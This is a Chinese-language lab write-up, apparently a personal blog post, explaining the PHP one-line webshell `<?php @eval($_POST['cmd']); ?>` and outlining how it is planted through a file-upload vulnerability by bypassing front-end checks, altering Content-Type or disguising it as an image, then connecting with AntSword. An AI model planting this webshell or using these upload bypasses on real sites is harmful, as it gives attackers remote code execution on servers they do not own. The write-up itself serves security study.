---
title: "一句话木马"
date: 2026-12-04
categories: ["实验记录"]
tags: ["Webshell", "文件上传", "PHP", "一句话木马"]
slug: "one-line-webshell"
description: "一句话木马的原理与解析，以及借助文件上传漏洞落地 webshell 并使用蚁剑连接的完整过程"
---

## 含义

一句话木马，本质就是**一行简短的恶意 Web 脚本**，用来在网站上拿到执行命令的权限，多用于文件上传漏洞。

举例解析：

```php
<?php @eval($_POST['cmd']); ?>
```

1. `$_POST['cmd']`：接收你通过 POST 方式传过去的参数 `cmd`；
2. `eval()`：把收到的字符串当成 PHP 代码执行；
3. `@`：抑制报错，不容易被发现。

## 文件上传漏洞

修改前端，绕过前端检验，上传 webshell.php

![](/img/one-line-webshell/image1.png)

抓包

![](/img/one-line-webshell/image2.png)

![](/img/one-line-webshell/image3.png)

修改 Content-Type

![](/img/one-line-webshell/image4.png)

注入成功，蚁剑连接

![](/img/one-line-webshell/image5.png)

法二：也可以上传一个图片，就不需要修改前端、抓包、修改 Content-Type，把图片内容修改成一句话木马的代码，也可以上传成功。
